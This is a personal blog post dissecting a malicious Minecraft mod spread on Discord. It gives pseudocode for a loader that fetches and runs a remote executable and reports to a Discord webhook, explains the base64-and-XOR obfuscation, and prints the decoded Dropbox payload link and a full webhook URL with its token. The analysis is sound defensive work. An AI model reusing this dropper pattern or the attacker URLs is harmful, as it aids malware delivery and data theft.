---
share: true
title: "A Night to Report / A Tale on Script Kiddies"
summary: "Malware on Discord - have you gotten it?"
date: 2026-07-15
image: "[[pasted-image-20260715025808-1.png]]"
---

I have been thinking about what my first post here should be. I have the perfect one, but gosh it's a long one.

So I have decided to do something shorter, that starts with a question: *have you ever gotten malware from a rando on Discord?*

---

Well, I haven't. Which is UGH!\
Now, of course I don't want to be infected, but I don't think I *would* get infected in the first place? Since I am not onboard with running unknown executables and all.

However, some people do that. Not because they are dumb, but because sometimes danger lurks far away. If you got an "ALBANIAN_RANSOMWARE.bat" file, you probably wouldn't run it. But what if you just got a Minecraft mod? One that passes VirusTotal with no detections whatsoever?

![](../attachments/pasted-image-20260715020136-1.png)

This is what happened to a friend of mine. He didn't run it, of course. But he sent it to me! Ghidra and I had fun. This is a little dissection on the malware he got.

---

![](../attachments/pasted-image-20260715020459-1.png)

Everything starts with a user (probably a hacked account) asking my friend if they could join their Minecraft SMP. They said their mods weren't on Modrinth and to import a zip file into Curseforge instead. Sounds safe!

Extracting the zip doesn't reveal anything abnormal - it says it contains Sodium 0.7.0 for Fabric & Minecraft 1.21.1. Sodium is a mod for enhancing graphics performance and this is the *first* red flag. There is no 0.7.0 for Minecraft 1.21.1. Lousy work!

Also, since this was the only jar file, it was obvious it carried the malicious code. I threw the jar file onto Ghidra and I kid you not, there were only 2 classes: `EchoVoiceBeta.class` and `EchoVoiceBetaClient.class`. Remember how I said this is supposed to be a graphics mod? Yeah...

---

The first file, EchoVoiceBeta.class, had nothing. It was a Hello World example for Fabric mods.

![](../attachments/pasted-image-20260715021445-1.png)

The second file was way more interesting though.

![](../attachments/pasted-image-20260715025808-1.png)

It had more methods, namely a lambda on `onInitializeClient`, `gonder`, and `coz`. We will run through its lifecycle.\
First, we start off by printing some things to stdout and calling the lambda.

```
run lambda asynchonously
println("[EchoVoiceBeta] Mod yuklendi, Minecraft basliyor...");
```

And if you are wondering, the text translates to "Mod loaded, Minecraft is starting..."\
The lambda has a lot of code, so I simplified it to pseudocode:

```
reportUrl   = decrypt(...) // called coz
payloadUrl  = decrypt(...) // called coz
payloadPath = %TEMP%\FabricInstaller.exe

sleep(random 3 to 8 s)

download(payloadUrl, payloadPath)

if payload missing or <1 KB:
    report("download failed") // called gonder; og text is "hata: dosya bulunamadi veya cok kucu"
    return

sleep(random 1 to 3 s)

repeat up to 3 times:
    launch payload with ProcessBuilder
    if process stays alive:
        report(success) // called gonder
        return

launch payload with Runtime.exec() as fallback
```

As you can see, there are 2 `coz`/`decrypt` calls, and that's because the malware hides its Discord webhook URL and the malicious executable to avoid detection - hence why VirusTotal couldn't detect anything.

![](../attachments/pasted-image-20260715022449-1.png)

However, one can just see what `coz` does. It's not a lot: it decodes the base 64 and then uses XOR with the key `0x4B`. That produces 2 links (both dead now):

```
https://discord.com/api/webhooks/1524870256118726728/TW1IjpM9xr3VrkCl832q8DDryqrkMmMYpR6F7Lh8Dczom-et6eLQbZP8HixL0sFKEJtl

https://www.dropbox.com/scl/fi/vrw52v3jvqz296nggnn5o/javaw.exe?rlkey=1qzcwtou1hjghai1kw1de92ti&st=rkcmizvk&dl=1
```

The Discord webhook was a jackpot for me, since a GET request returns info on the guild and channel the webhook servers.

```json
{
	"application_id": null,
	"avatar": null,
    "channel_id": "1524870237042905179",
    "guild_id": "1493711493827395594",
    "id": "1524870256118726728",
    "name": "Captain Hook",
    "type": 1,
    "token": "snip",
    "url": "snip"
}
```

With the new-found IDs, my friend replied, saying the mod wasn't working because the webhook was not sending anything, and then he sent the URL. I hope the script kiddie got mad.

![](../attachments/pasted-image-20260715023521-1.png)

Needless to say, the webhook got deleted minutes after. Unfortunately, they also took down the Dropbox URL (or it was down before that), so I couldn't download the main payload (which would have made this a way better post). At least I had all the needed info to report them to Dropbox and Discord.

![](../attachments/pasted-image-20260709215705-1.png)

And then 3 minutes later Discord closed the ticket because "*reports about messages should be made from within the app.*" My friend reported it, but it made me think about how serious Discord takes their users' security. Not a lot, clearly!

![](../attachments/pasted-image-20260709220315-1.png)

And this is it. The end...?

I like analyzing this kind of stuff, so I had a good time. My next post will also be similar but **WAAY** better - I will analyze Red Star OS 3.0 and do a deep dive into authors, how fingerprinting within the system works, etc.

If you have any fun malware for me to analyze, please send it my way... or not?\
Don't send me unsolicited malware I *guess*; buy me a drink first, send me an e-mail, say Hello... but do send the malware at some point.

Thanks for reading!
